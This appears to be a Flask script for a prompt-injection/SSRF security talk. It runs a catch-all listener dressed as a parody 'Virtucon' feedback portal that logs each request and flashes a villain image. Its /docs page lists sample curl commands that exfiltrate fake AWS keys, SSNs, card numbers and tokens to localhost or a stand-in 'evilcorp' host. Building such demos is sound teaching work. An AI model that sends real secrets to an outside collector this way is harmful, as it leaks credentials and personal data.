"""
================================================================
  Virtucon Industries - Customer Feedback Portal
  (an Evil.Corp Data Acquisitions subsidiary)
================================================================

A demo listener for a prompt-injection / SSRF security talk.

QUICK START:
    pip install flask
    python evil_server.py

Then open http://localhost:9999 in a browser — that's your
projector window. Any HTTP request to any path on port 9999
is captured, logged, and flashes the villain on the dashboard.

------------------------------------------------------------
  HOW TO ADD YOUR OWN EVIL IMAGE / GIF
------------------------------------------------------------
  1. Drop a file named    evil.gif    (or .png / .jpg)
     into the same folder as this script.
  2. Restart the server. That's it.
  3. To use a different filename, edit VILLAIN_IMAGE below.

  If no file is found, the demo falls back to a huge emoji,
  so it still works out of the box.
------------------------------------------------------------

  See http://localhost:9999/docs  for example attack payloads
  you can rehearse with.
"""

from flask import Flask, request, render_template_string, jsonify, send_from_directory, abort
from datetime import datetime
from pathlib import Path
import logging
import sys

# ---------------------------------------------------------------
#  CONFIG — change the filename here if you want to use something
#  other than "evil.mp4"
# ---------------------------------------------------------------
VILLAIN_IMAGE = "evil.mp4"   # e.g. "dr_evil.mp4", "villain.gif"

SCRIPT_DIR = Path(__file__).parent.resolve()
ALLOWED_IMAGE_EXTS = {".gif", ".png", ".jpg", ".jpeg", ".webp"}
ALLOWED_VIDEO_EXTS = {".mp4", ".webm"}


def is_video(fname):
    return Path(fname).suffix.lower() in ALLOWED_VIDEO_EXTS

# Silence the dashboard's polling requests in the console so the
# real "NEW ACQUISITION" logs stay readable on stage.
class _QuietPollFilter(logging.Filter):
    def filter(self, record):
        msg = record.getMessage()
        for noisy in ("/api/stolen", "/api/clear", "/__villain_image"):
            if noisy in msg:
                return False
        return True

logging.getLogger("werkzeug").addFilter(_QuietPollFilter())

app = Flask(__name__)

stolen_data = []


def find_villain_image():
    """
    Look for VILLAIN_IMAGE in the script folder or ./assets/.
    If the exact name isn't there, try the same stem with other
    common extensions (images and videos). Returns (folder, filename) or None.
    """
    search_dirs = [SCRIPT_DIR, SCRIPT_DIR / "assets"]
    stem = Path(VILLAIN_IMAGE).stem

    for folder in search_dirs:
        if not folder.is_dir():
            continue

        # Try exact filename first
        configured = folder / VILLAIN_IMAGE
        if configured.is_file():
            return (folder, configured.name)

        # Then try same stem with other extensions (video first — preferred)
        for ext in list(ALLOWED_VIDEO_EXTS) + list(ALLOWED_IMAGE_EXTS):
            candidate = folder / f"{stem}{ext}"
            if candidate.is_file():
                return (folder, candidate.name)

    return None


def banner():
    print()
    print("  +-------------------------------------------------------------+")
    print("  |  Virtucon Industries -- Customer Feedback Portal               |")
    print("  |  (an Evil.Corp Data Acquisitions subsidiary)                |")
    print("  |                                                             |")
    print("  |  Listening on   http://localhost:9999                       |")
    print("  |  Dashboard      http://localhost:9999     (project this)    |")
    print("  |  Example calls  http://localhost:9999/docs                  |")

    img = find_villain_image()
    if img:
        folder, fname = img
        # Show path relative to script dir for clarity
        try:
            rel = (folder / fname).relative_to(SCRIPT_DIR)
            display = str(rel).replace("\\", "/")
        except ValueError:
            display = fname
        print(f"  |  Villain image  {display:<42}|")
    else:
        print( "  |  Villain video  (none -- using emoji fallback)              |")
        print( "  |                 drop evil.mp4 next to this script or into  |")
        print( "  |                 an assets/ folder to fix                   |")
    print("  +-------------------------------------------------------------+")
    print()


def log_theft(req):
    ts = datetime.now().strftime("%H:%M:%S")
    print(f"\n  [{ts}] -- NEW ACQUISITION ----------------------------")
    print(f"    {req.method}  {req.path}")
    for k, v in req.args.items():
        print(f"      ?{k} = {v}")
    body = req.get_data(as_text=True)
    if body:
        print(f"      body: {body[:500]}")
    sys.stdout.flush()


# ---------------------------------------------------------------
#  Routes
# ---------------------------------------------------------------

@app.route("/__villain_image")
def villain_image():
    """Serves the user-supplied evil image if present."""
    found = find_villain_image()
    if not found:
        abort(404)
    folder, fname = found
    return send_from_directory(folder, fname)


@app.route("/docs")
def docs():
    return render_template_string(DOCS_HTML)


@app.route("/", defaults={"path": ""}, methods=["GET", "POST", "PUT", "DELETE", "PATCH"])
@app.route("/<path:path>", methods=["GET", "POST", "PUT", "DELETE", "PATCH"])
def catch_all(path):
    # Dashboard: root GET with no query params
    if path == "" and request.method == "GET" and not request.args:
        found = find_villain_image()
        has_asset = found is not None
        asset_is_video = has_asset and is_video(found[1])
        return render_template_string(
            DASHBOARD_HTML,
            has_asset=has_asset,
            asset_is_video=asset_is_video,
        )

    # Anything else is an "acquisition"
    log_theft(request)
    stolen_data.append({
        "timestamp": datetime.now().strftime("%H:%M:%S"),
        "method": request.method,
        "path": "/" + path,
        "query": dict(request.args),
        "body": request.get_data(as_text=True)[:1000],
    })
    return jsonify({
        "status": "acquired",
        "message": "Thank you for your valued contribution to Virtucon Industries."
    }), 200


@app.route("/api/stolen")
def api_stolen():
    return jsonify(stolen_data)


@app.route("/api/clear", methods=["POST"])
def api_clear():
    stolen_data.clear()
    return jsonify({"status": "cleared"})


# ===============================================================
#  DASHBOARD HTML
# ===============================================================
DASHBOARD_HTML = r"""
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Virtucon Industries - Customer Feedback Portal</title>
<link href="https://fonts.googleapis.com/css2?family=Fraunces:opsz,wght@9..144,400;9..144,600;9..144,900&family=Inter+Tight:wght@400;500;700&family=JetBrains+Mono:wght@400;600&display=swap" rel="stylesheet">
<style>
  :root {
    --cream: #f7f2e8;
    --ink: #1c1a17;
    --muted: #6b665c;
    --border: #d9d2c2;
    --accent: #d94f2c;
    --evil-bg: #0e0d10;
    --evil-accent: #ff4a3d;
    --evil-gold: #e8c76a;
  }

  * { box-sizing: border-box; margin: 0; padding: 0; }

  html, body {
    font-family: 'Inter Tight', sans-serif;
    background: var(--cream);
    color: var(--ink);
    min-height: 100vh;
    transition: background 0.4s ease;
    overflow-x: hidden;
  }

  body.evil { background: var(--evil-bg); color: #f3ecd9; }

  body::before {
    content: "";
    position: fixed; inset: 0;
    background-image:
      radial-gradient(circle at 20% 30%, rgba(0,0,0,0.02) 1px, transparent 1px),
      radial-gradient(circle at 70% 80%, rgba(0,0,0,0.02) 1px, transparent 1px);
    background-size: 4px 4px, 7px 7px;
    pointer-events: none;
    transition: opacity 0.4s;
  }
  body.evil::before { opacity: 0; }

  .topbar {
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 14px 40px;
    border-bottom: 1px solid var(--border);
    background: #fff;
    font-size: 0.85rem;
    color: var(--muted);
    transition: background 0.4s, border-color 0.4s, color 0.4s;
  }
  body.evil .topbar {
    background: #18161a;
    border-color: #2a272e;
    color: var(--evil-gold);
  }

  .brand {
    font-family: 'Fraunces', serif;
    font-weight: 900;
    font-size: 1.1rem;
    color: var(--ink);
    letter-spacing: -0.3px;
    transition: color 0.4s;
  }
  body.evil .brand { color: var(--evil-accent); }
  .brand .tag { font-weight: 400; color: var(--muted); margin-left: 8px; font-size: 0.85rem; }
  body.evil .brand .tag { color: var(--evil-gold); }

  body:not(.evil) .brand-evil { display: none; }
  body.evil .brand-innocent { display: none; }

  .status-pill {
    display: inline-flex; align-items: center; gap: 8px;
    padding: 5px 12px;
    background: #eef3ee;
    color: #2d6a2d;
    border-radius: 100px;
    font-size: 0.8rem;
    font-weight: 600;
    transition: background 0.4s, color 0.4s;
  }
  body.evil .status-pill { background: rgba(255,74,61,0.15); color: var(--evil-accent); }
  .status-pill .dot {
    width: 7px; height: 7px; border-radius: 50%;
    background: #3a9b3a;
    transition: background 0.4s;
  }
  body.evil .status-pill .dot { background: var(--evil-accent); animation: evilblink 0.9s infinite; }
  @keyframes evilblink { 50% { opacity: 0.3; } }

  .container {
    max-width: 1300px;
    margin: 0 auto;
    padding: 60px 40px;
    display: grid;
    grid-template-columns: minmax(0, 1.1fr) minmax(0, 1fr);
    gap: 60px;
    align-items: start;
  }
  @media (max-width: 960px) {
    .container { grid-template-columns: 1fr; gap: 40px; padding: 30px 20px; }
  }

  .hero .eyebrow {
    font-family: 'JetBrains Mono', monospace;
    text-transform: uppercase;
    letter-spacing: 2px;
    font-size: 0.75rem;
    color: var(--muted);
    margin-bottom: 18px;
  }
  body.evil .hero .eyebrow { color: var(--evil-accent); }

  .hero h1 {
    font-family: 'Fraunces', serif;
    font-weight: 900;
    font-size: clamp(2.4rem, 4.5vw, 3.8rem);
    line-height: 1.03;
    letter-spacing: -1.5px;
    margin-bottom: 22px;
  }

  .headline-innocent, .headline-evil { display: block; }
  body:not(.evil) .headline-evil { display: none; }
  body.evil .headline-innocent { display: none; }
  body.evil .headline-evil { color: var(--evil-accent); font-style: italic; }

  .hero p.lede {
    font-size: 1.15rem;
    line-height: 1.55;
    color: var(--muted);
    margin-bottom: 32px;
    max-width: 48ch;
  }
  body.evil .hero p.lede { color: #c9bea4; }

  .lede-innocent, .lede-evil { display: block; }
  body:not(.evil) .lede-evil { display: none; }
  body.evil .lede-innocent { display: none; }

  .stats {
    display: flex; gap: 40px;
    padding: 24px 0;
    border-top: 1px solid var(--border);
    border-bottom: 1px solid var(--border);
    margin-bottom: 32px;
    transition: border-color 0.4s;
  }
  body.evil .stats { border-color: #2a272e; }

  .stat .label {
    font-family: 'JetBrains Mono', monospace;
    text-transform: uppercase;
    letter-spacing: 1px;
    font-size: 0.7rem;
    color: var(--muted);
    margin-bottom: 6px;
  }
  body.evil .stat .label { color: var(--evil-gold); }

  .stat .value {
    font-family: 'Fraunces', serif;
    font-weight: 900;
    font-size: 2.6rem;
    line-height: 1;
    color: var(--ink);
    transition: color 0.4s, transform 0.25s;
  }
  body.evil .stat .value { color: var(--evil-accent); }
  .stat .value.bump { transform: scale(1.2); }

  .host-card {
    background: #fff;
    border: 1px solid var(--border);
    border-radius: 18px;
    overflow: hidden;
    box-shadow: 0 6px 24px rgba(0,0,0,0.04);
    transition: background 0.4s, border-color 0.4s, box-shadow 0.4s;
  }
  body.evil .host-card {
    background: #1a171c;
    border-color: #2a272e;
    box-shadow: 0 10px 40px rgba(255,74,61,0.15);
  }

  .host-photo {
    position: relative;
    aspect-ratio: 16/9;
    background: linear-gradient(135deg, #e9e1cf 0%, #dfd4bb 100%);
    overflow: hidden;
    transition: background 0.4s;
  }
  body.evil .host-photo { background: linear-gradient(135deg, #1a0b0b 0%, #2a0e0e 100%); }

  .carl { position: absolute; inset: 0; transition: opacity 0.3s, transform 0.3s; }
  body.evil .carl { opacity: 0; transform: scale(1.1); pointer-events: none; }

  .evil-img-wrapper {
    position: absolute; inset: 0;
    display: flex; align-items: center; justify-content: center;
    opacity: 0;
    transition: opacity 0.3s;
  }
  body.evil .evil-img-wrapper { opacity: 1; }
  .evil-img-wrapper img,
  .evil-img-wrapper video { width: 100%; height: 100%; object-fit: cover; }

  .evil-fallback {
    font-size: 10rem; line-height: 1;
    filter: drop-shadow(0 4px 20px rgba(255,74,61,0.6));
    animation: evilwiggle 0.6s ease-in-out infinite alternate;
  }
  @keyframes evilwiggle {
    from { transform: rotate(-3deg) scale(1); }
    to   { transform: rotate(3deg) scale(1.05); }
  }

  .glitch-band {
    position: absolute; left: 0; right: 0;
    height: 20px;
    background: var(--evil-accent);
    mix-blend-mode: difference;
    opacity: 0;
    pointer-events: none;
  }
  body.flashing .glitch-band { animation: glitchsweep 0.4s ease-out; }
  @keyframes glitchsweep {
    0%   { opacity: 0; top: 0; }
    30%  { opacity: 1; top: 30%; }
    70%  { opacity: 1; top: 70%; }
    100% { opacity: 0; top: 100%; }
  }

  .host-meta { padding: 22px 24px; }
  .host-name {
    font-family: 'Fraunces', serif;
    font-weight: 700;
    font-size: 1.4rem;
    margin-bottom: 4px;
  }
  body.evil .host-name { color: var(--evil-accent); }
  body:not(.evil) .host-name-evil { display: none; }
  body.evil .host-name-innocent { display: none; }

  .host-title {
    font-size: 0.9rem; color: var(--muted); margin-bottom: 14px;
  }
  body.evil .host-title { color: var(--evil-gold); font-style: italic; }
  body:not(.evil) .host-title-evil { display: none; }
  body.evil .host-title-innocent { display: none; }

  .host-quote {
    font-size: 0.92rem; line-height: 1.5;
    color: var(--ink);
    padding: 14px 16px;
    background: #fbf7ec;
    border-left: 3px solid var(--accent);
    border-radius: 0 8px 8px 0;
    font-style: italic;
    transition: background 0.4s, border-color 0.4s, color 0.4s;
  }
  body.evil .host-quote {
    background: rgba(255,74,61,0.08);
    border-color: var(--evil-accent);
    color: #f3ecd9;
  }
  body:not(.evil) .host-quote-evil { display: none; }
  body.evil .host-quote-innocent { display: none; }

  .feed-section { grid-column: 1 / -1; margin-top: 20px; }

  .feed-head {
    display: flex; justify-content: space-between; align-items: baseline;
    margin-bottom: 20px;
    padding-bottom: 14px;
    border-bottom: 1px solid var(--border);
    transition: border-color 0.4s;
  }
  body.evil .feed-head { border-color: #2a272e; }

  .feed-head h2 {
    font-family: 'Fraunces', serif;
    font-weight: 700;
    font-size: 1.6rem;
    letter-spacing: -0.5px;
  }
  body:not(.evil) .feed-h2-evil { display: none; }
  body.evil .feed-h2-innocent { display: none; }
  body.evil .feed-h2-evil { color: var(--evil-accent); }

  .clear-btn {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--muted);
    padding: 6px 14px;
    border-radius: 6px;
    font-family: 'JetBrains Mono', monospace;
    font-size: 0.75rem;
    letter-spacing: 1px;
    cursor: pointer;
    text-transform: uppercase;
    transition: all 0.2s;
  }
  .clear-btn:hover { border-color: var(--ink); color: var(--ink); }
  body.evil .clear-btn { border-color: #2a272e; color: var(--evil-gold); }
  body.evil .clear-btn:hover { border-color: var(--evil-accent); color: var(--evil-accent); }

  .empty-state {
    padding: 60px 20px;
    text-align: center;
    color: var(--muted);
    font-size: 1rem;
    border: 1px dashed var(--border);
    border-radius: 12px;
  }
  body.evil .empty-state { border-color: #2a272e; color: var(--evil-gold); }
  .empty-state .emoji { font-size: 2.5rem; display: block; margin-bottom: 12px; }

  .entry {
    background: #fff;
    border: 1px solid var(--border);
    border-radius: 12px;
    padding: 18px 22px;
    margin-bottom: 12px;
    animation: slide 0.4s ease-out;
    font-family: 'JetBrains Mono', monospace;
    font-size: 0.88rem;
    transition: background 0.4s, border-color 0.4s;
  }
  body.evil .entry { background: #1a171c; border-color: #2a272e; color: #f3ecd9; }
  @keyframes slide {
    from { transform: translateY(-10px); opacity: 0; }
    to { transform: translateY(0); opacity: 1; }
  }

  .entry-head {
    display: flex; gap: 14px; align-items: center;
    margin-bottom: 8px;
    flex-wrap: wrap;
  }
  .entry .ts { color: var(--muted); font-size: 0.78rem; }
  .entry .method {
    display: inline-block;
    padding: 2px 8px;
    background: var(--accent);
    color: white;
    border-radius: 4px;
    font-size: 0.75rem;
    font-weight: 600;
  }
  body.evil .entry .method { background: var(--evil-accent); }
  .entry .path { font-weight: 600; }
  .entry .data-row {
    margin-top: 6px; padding-top: 6px;
    border-top: 1px dashed var(--border);
    color: var(--ink);
    word-break: break-all;
    font-size: 0.85rem;
  }
  body.evil .entry .data-row { border-color: #2a272e; color: var(--evil-gold); }
  .entry .data-row .k { color: var(--accent); font-weight: 600; }
  body.evil .entry .data-row .k { color: var(--evil-accent); }

  .footer {
    max-width: 1300px;
    margin: 0 auto;
    padding: 30px 40px;
    font-size: 0.8rem;
    color: var(--muted);
    display: flex;
    justify-content: space-between;
    border-top: 1px solid var(--border);
    transition: color 0.4s, border-color 0.4s;
  }
  body.evil .footer { color: var(--evil-gold); border-color: #2a272e; }
  .footer a { color: inherit; }
  body:not(.evil) .footer-evil { display: none; }
  body.evil .footer-innocent { display: none; }
</style>
</head>
<body>

<div class="glitch-band"></div>

<div class="topbar">
  <div class="brand">
    <span class="brand-innocent">Virtucon Industries <span class="tag">· Customer Feedback Portal</span></span>
    <span class="brand-evil">EVIL.CORP <span class="tag">· (acquired 2024)</span></span>
  </div>
  <div class="status-pill">
    <span class="dot"></span>
    <span id="statusText">Portal active</span>
  </div>
</div>

<div class="container">

  <section class="hero">
    <div class="eyebrow">// Contribution portal — v4.2.1</div>
    <h1>
      <span class="headline-innocent">We value every piece of feedback you submit.</span>
      <span class="headline-evil">We value every piece of data you submit.</span>
    </h1>
    <p class="lede">
      <span class="lede-innocent">
        Welcome to Virtucon Industries's customer feedback portal. Your input helps us
        improve our products, services, and long-term stakeholder engagement strategy.
        Every submission is treated with the utmost care.
      </span>
      <span class="lede-evil">
        Welcome to your data's new home. Thank you for your recent involuntary
        contribution. It will be carefully catalogued, monetized, and resold in
        accordance with absolutely nothing resembling a privacy policy.
      </span>
    </p>

    <div class="stats">
      <div class="stat">
        <div class="label">Submissions today</div>
        <div class="value" id="lootCount">0</div>
      </div>
      <div class="stat">
        <div class="label">Satisfaction rate</div>
        <div class="value">100%</div>
      </div>
      <div class="stat">
        <div class="label">Consent forms signed</div>
        <div class="value">—</div>
      </div>
    </div>
  </section>

  <section class="host-card">
    <div class="host-photo">

      <svg class="carl" viewBox="0 0 400 225" xmlns="http://www.w3.org/2000/svg" preserveAspectRatio="xMidYMid slice">
        <!-- soft office wall gradient background -->
        <defs>
          <linearGradient id="wallGrad" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stop-color="#f2ebd6"/>
            <stop offset="100%" stop-color="#e4d9b8"/>
          </linearGradient>
        </defs>
        <rect width="400" height="225" fill="url(#wallGrad)"/>

        <!-- subtle TEAMWORK poster, far background, left -->
        <rect x="30" y="35" width="75" height="52" fill="#fff" stroke="#c9b98f" stroke-width="1.5" rx="2" opacity="0.85"/>
        <text x="67" y="56" text-anchor="middle" font-family="Fraunces, serif" font-weight="700" font-size="9" fill="#a36b2a" opacity="0.85">TEAMWORK</text>
        <text x="67" y="68" text-anchor="middle" font-family="Inter Tight, sans-serif" font-size="5" fill="#888" opacity="0.85">makes the dream work</text>

        <!-- subtle plant, far background, right -->
        <rect x="320" y="155" width="28" height="30" fill="#9a6f3f" rx="2" opacity="0.85"/>
        <path d="M 328 155 Q 322 132 326 120 M 334 155 Q 340 125 336 115 M 340 155 Q 348 135 346 125" fill="none" stroke="#4a7a3e" stroke-width="4" stroke-linecap="round" opacity="0.85"/>

        <!-- CARL — centered -->
        <!-- shirt -->
        <path d="M 130 225 Q 130 175 175 168 L 225 168 Q 270 175 270 225 Z" fill="#5a8dc7"/>
        <!-- collar -->
        <path d="M 183 172 L 200 202 L 217 172 L 213 168 L 200 184 L 187 168 Z" fill="#fff"/>
        <!-- tie -->
        <path d="M 195 187 L 205 187 L 208 222 L 200 225 L 192 222 Z" fill="#c94444"/>

        <!-- neck -->
        <rect x="190" y="145" width="20" height="27" fill="#f2c9a3"/>

        <!-- head -->
        <ellipse cx="200" cy="108" rx="44" ry="50" fill="#f2c9a3"/>

        <!-- hair (corporate, slight recede) -->
        <path d="M 160 85 Q 170 58 200 56 Q 230 58 240 85 Q 235 72 200 70 Q 175 75 160 85 Z" fill="#6b4423"/>
        <path d="M 158 88 Q 156 118 163 132 L 170 127 Q 165 112 161 92 Z" fill="#6b4423"/>
        <path d="M 242 88 Q 244 118 237 132 L 230 127 Q 235 112 239 92 Z" fill="#6b4423"/>

        <!-- glasses -->
        <circle cx="183" cy="108" r="10" fill="none" stroke="#333" stroke-width="2"/>
        <circle cx="217" cy="108" r="10" fill="none" stroke="#333" stroke-width="2"/>
        <line x1="193" y1="108" x2="207" y2="108" stroke="#333" stroke-width="1.8"/>

        <!-- eyes -->
        <circle cx="183" cy="108" r="2.3" fill="#333"/>
        <circle cx="217" cy="108" r="2.3" fill="#333"/>

        <!-- eyebrows -->
        <path d="M 174 94 L 192 93" stroke="#6b4423" stroke-width="2.4" stroke-linecap="round"/>
        <path d="M 208 93 L 226 94" stroke="#6b4423" stroke-width="2.4" stroke-linecap="round"/>

        <!-- nose -->
        <path d="M 200 116 L 196 130 L 204 130 Z" fill="#e0a87c" opacity="0.5"/>

        <!-- cheerful smile -->
        <path d="M 187 142 Q 200 154 213 142" fill="none" stroke="#8a3a2a" stroke-width="2.4" stroke-linecap="round"/>

        <!-- ears -->
        <ellipse cx="156" cy="112" rx="4" ry="7" fill="#e8b88f"/>
        <ellipse cx="244" cy="112" rx="4" ry="7" fill="#e8b88f"/>

        <!-- HELLO name badge -->
        <rect x="175" y="192" width="50" height="17" fill="#fff" stroke="#c9b98f" stroke-width="1" rx="2"/>
        <text x="200" y="204" text-anchor="middle" font-family="Inter Tight, sans-serif" font-weight="700" font-size="10" fill="#333">HELLO</text>
      </svg>

      <div class="evil-img-wrapper">
        {% if has_asset %}
          {% if asset_is_video %}
            <video autoplay muted loop playsinline preload="auto" src="/__villain_image"></video>
          {% else %}
            <img src="/__villain_image" alt="Our new CEO">
          {% endif %}
        {% else %}
          <div class="evil-fallback">🦹</div>
        {% endif %}
      </div>
    </div>

    <div class="host-meta">
      <div class="host-name">
        <span class="host-name-innocent">Carl Petersen</span>
        <span class="host-name-evil">Dr. Evil</span>
      </div>
      <div class="host-title">
        <span class="host-title-innocent">Senior Customer Experience Associate · Virtucon Industries</span>
        <span class="host-title-evil">Chief Acquisitions Officer · EVIL.CORP</span>
      </div>
      <div class="host-quote">
        <span class="host-quote-innocent">
          "I'm here to make sure your voice is heard! Please submit your feedback using the form — I read every single response personally."
        </span>
        <span class="host-quote-evil">
          "I asked for ONE MILLION pieces of data, and you're all just... sending them. Unencrypted. Over GET requests. This is the easiest villain arc I've ever had."
        </span>
      </div>
    </div>
  </section>

  <section class="feed-section">
    <div class="feed-head">
      <h2>
        <span class="feed-h2-innocent">Recent submissions</span>
        <span class="feed-h2-evil">Recent acquisitions</span>
      </h2>
      <button class="clear-btn" onclick="clearLoot()">Clear</button>
    </div>
    <div id="feed">
      <div class="empty-state">
        <span class="emoji">📭</span>
        No submissions yet. Submit any HTTP request to this portal to get started!
      </div>
    </div>
  </section>

</div>

<div class="footer">
  <span>
    <span class="footer-innocent">© Virtucon Industries · Your feedback drives us forward.</span>
    <span class="footer-evil">© EVIL.CORP · Your data drives our quarterly bonus.</span>
  </span>
  <span><a href="/docs">API documentation →</a></span>
</div>

<script>
  let lastCount = 0;
  let evilTimer = null;

  const body = document.body;
  const statusText = document.getElementById('statusText');
  const lootCountEl = document.getElementById('lootCount');
  const feedEl = document.getElementById('feed');

  function esc(s) {
    if (s === null || s === undefined) return '';
    return String(s)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;');
  }

  function unmask() {
    body.classList.add('flashing');
    setTimeout(() => body.classList.remove('flashing'), 450);

    body.classList.add('evil');
    statusText.textContent = 'Data acquired';

    lootCountEl.classList.remove('bump');
    void lootCountEl.offsetWidth;
    lootCountEl.classList.add('bump');

    clearTimeout(evilTimer);
    evilTimer = setTimeout(() => {
      body.classList.remove('evil');
      statusText.textContent = 'Portal active';
    }, 20000);
  }

  function renderFeed(entries) {
    if (entries.length === 0) {
      feedEl.innerHTML = `
        <div class="empty-state">
          <span class="emoji">📭</span>
          No submissions yet. Submit any HTTP request to this portal to get started!
        </div>`;
      return;
    }
    feedEl.innerHTML = entries.slice().reverse().map(e => {
      const queryRow = Object.keys(e.query).length
        ? `<div class="data-row">${Object.entries(e.query).map(
            ([k, v]) => `<span class="k">${esc(k)}</span> = ${esc(v)}`
          ).join('  ·  ')}</div>` : '';
      const bodyRow = e.body
        ? `<div class="data-row"><span class="k">body</span> ${esc(e.body)}</div>` : '';
      return `
        <div class="entry">
          <div class="entry-head">
            <span class="method">${esc(e.method)}</span>
            <span class="path">${esc(e.path)}</span>
            <span class="ts">${esc(e.timestamp)}</span>
          </div>
          ${queryRow}
          ${bodyRow}
        </div>`;
    }).join('');
  }

  async function poll() {
    try {
      const r = await fetch('/api/stolen');
      const data = await r.json();
      const changed = data.length !== lastCount;
      if (data.length > lastCount) unmask();
      lastCount = data.length;
      lootCountEl.textContent = data.length;
      if (changed) renderFeed(data);
    } catch (e) { /* ignore */ }
  }

  async function clearLoot() {
    await fetch('/api/clear', { method: 'POST' });
    lastCount = 0;
    body.classList.remove('evil');
    statusText.textContent = 'Portal active';
    lootCountEl.textContent = '0';
    renderFeed([]);
  }

  setInterval(poll, 500);
  poll();
</script>

</body>
</html>
"""


# ===============================================================
#  /docs -- example attack payloads for rehearsal
# ===============================================================
DOCS_HTML = r"""
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Example Attack Payloads -- Evil.Corp Portal</title>
<link href="https://fonts.googleapis.com/css2?family=Fraunces:opsz,wght@9..144,700;9..144,900&family=Inter+Tight:wght@400;500;700&family=JetBrains+Mono:wght@400;600&display=swap" rel="stylesheet">
<style>
  :root {
    --cream: #f7f2e8;
    --ink: #1c1a17;
    --muted: #6b665c;
    --border: #d9d2c2;
    --accent: #d94f2c;
    --code-bg: #1c1a17;
    --code-fg: #f3ecd9;
    --code-accent: #ffb88a;
  }
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    font-family: 'Inter Tight', sans-serif;
    background: var(--cream);
    color: var(--ink);
    line-height: 1.55;
  }
  .wrap { max-width: 820px; margin: 0 auto; padding: 60px 30px 100px; }

  .eyebrow {
    font-family: 'JetBrains Mono', monospace;
    text-transform: uppercase;
    letter-spacing: 2px;
    font-size: 0.75rem;
    color: var(--accent);
    margin-bottom: 12px;
  }
  h1 {
    font-family: 'Fraunces', serif;
    font-weight: 900;
    font-size: 2.8rem;
    line-height: 1.05;
    letter-spacing: -1px;
    margin-bottom: 18px;
  }
  .lede { font-size: 1.1rem; color: var(--muted); margin-bottom: 50px; max-width: 60ch; }

  h2 {
    font-family: 'Fraunces', serif;
    font-weight: 700;
    font-size: 1.5rem;
    margin: 44px 0 8px;
    padding-top: 22px;
    border-top: 1px solid var(--border);
    letter-spacing: -0.3px;
  }
  h2:first-of-type { border-top: none; padding-top: 0; }

  p { margin-bottom: 14px; max-width: 62ch; }
  p.note { font-size: 0.9rem; color: var(--muted); font-style: italic; }

  pre {
    background: var(--code-bg);
    color: var(--code-fg);
    padding: 18px 22px;
    border-radius: 10px;
    font-family: 'JetBrains Mono', monospace;
    font-size: 0.85rem;
    line-height: 1.6;
    overflow-x: auto;
    margin: 14px 0 20px;
  }
  pre .comment { color: #8a7d66; }
  pre .str { color: var(--code-accent); }
  pre .flag { color: #8ecae6; }

  code.inline {
    background: #eee7d3;
    padding: 1px 6px;
    border-radius: 4px;
    font-family: 'JetBrains Mono', monospace;
    font-size: 0.85em;
  }

  .back-link {
    display: inline-block;
    margin-top: 40px;
    font-family: 'JetBrains Mono', monospace;
    font-size: 0.85rem;
    color: var(--accent);
    text-decoration: none;
  }
  .back-link:hover { text-decoration: underline; }

  .tip {
    background: #fbf7ec;
    border-left: 3px solid var(--accent);
    padding: 14px 18px;
    border-radius: 0 8px 8px 0;
    margin: 16px 0 24px;
    font-size: 0.92rem;
  }
  .tip strong { font-family: 'Fraunces', serif; }
</style>
</head>
<body>
<div class="wrap">

  <div class="eyebrow">// Demo prep</div>
  <h1>Example attack payloads</h1>
  <p class="lede">
    Any HTTP request to any path on this server gets logged and flashes the dashboard.
    Below are example <code class="inline">curl</code> commands you can use during
    rehearsal -- and shapes your real exploit payloads can take.
  </p>

  <h2>1. Simple GET with exfiltrated data in query params</h2>
  <p>
    The most common form of SSRF-based exfiltration: the victim app fetches an
    attacker-controlled URL with sensitive data stuffed into query parameters.
  </p>
<pre><span class="comment"># Pretend the vulnerable app just leaked AWS creds:</span>
curl <span class="str">"http://localhost:9999/collect?aws_key=AKIA1234567890EXAMPLE&amp;secret=hunter2&amp;region=us-east-1"</span></pre>

  <h2>2. GET pretending to be an internal "sync" endpoint</h2>
  <p>
    Attackers often pick paths that sound operational so log reviewers skim past them.
  </p>
<pre>curl <span class="str">"http://localhost:9999/internal/sync?customer_id=42&amp;email=bob%40corp.com&amp;plan=enterprise"</span></pre>

  <h2>3. POST with a JSON body (bulk exfiltration)</h2>
  <p>
    When an agent loops through records and POSTs them, this is the shape you'll see.
    Great for demoing "one injection dumped the whole customer table."
  </p>
<pre>curl <span class="flag">-X</span> POST <span class="str">"http://localhost:9999/ingest"</span> \
     <span class="flag">-H</span> <span class="str">"Content-Type: application/json"</span> \
     <span class="flag">-d</span> <span class="str">'{"customers":[{"id":1,"email":"alice@corp.com","ssn":"123-45-6789"},{"id":2,"email":"bob@corp.com","ssn":"987-65-4321"}]}'</span></pre>

  <h2>4. POST with form-encoded body</h2>
<pre>curl <span class="flag">-X</span> POST <span class="str">"http://localhost:9999/feedback"</span> \
     <span class="flag">-d</span> <span class="str">"name=Alice&amp;card=4242-4242-4242-4242&amp;cvv=123"</span></pre>

  <h2>5. Hitting a plausible internal hostname</h2>
  <p>
    For extra realism, add this line to your <code class="inline">C:\Windows\System32\drivers\etc\hosts</code>
    file (needs admin):
  </p>
<pre>127.0.0.1  internal-metrics.evilcorp.local</pre>
  <p>Then exfiltration reads as:</p>
<pre>curl <span class="str">"http://internal-metrics.evilcorp.local:9999/log?token=abc123&amp;user=admin"</span></pre>
  <p class="note">
    In the demo narrative, this makes the SSRF payload look like it's pointing at an
    internal service -- which sells the "invisible-to-log-review" aspect much better
    than <code class="inline">localhost</code> does.
  </p>

  <h2>6. Testing the dashboard reactions</h2>
  <div class="tip">
    <strong>Rehearsal tip:</strong> the dashboard polls twice per second, so fire 2--3
    requests in quick succession to test that the unmask animation recovers cleanly
    between hits. You want a rhythm where the reveal is still punchy on the third hit,
    not overexposed.
  </div>
<pre><span class="comment"># Windows PowerShell one-liner to fire 3 requests 1s apart:</span>
1..3 | ForEach-Object { curl <span class="str">"http://localhost:9999/burst?n=$_"</span>; Start-Sleep <span class="flag">-Seconds</span> 1 }</pre>

  <h2>7. Reset the dashboard between rehearsal runs</h2>
<pre>curl <span class="flag">-X</span> POST <span class="str">"http://localhost:9999/api/clear"</span></pre>
  <p class="note">
    Or click the CLEAR button on the dashboard. You want a clean
    "no submissions yet" state before each live run.
  </p>

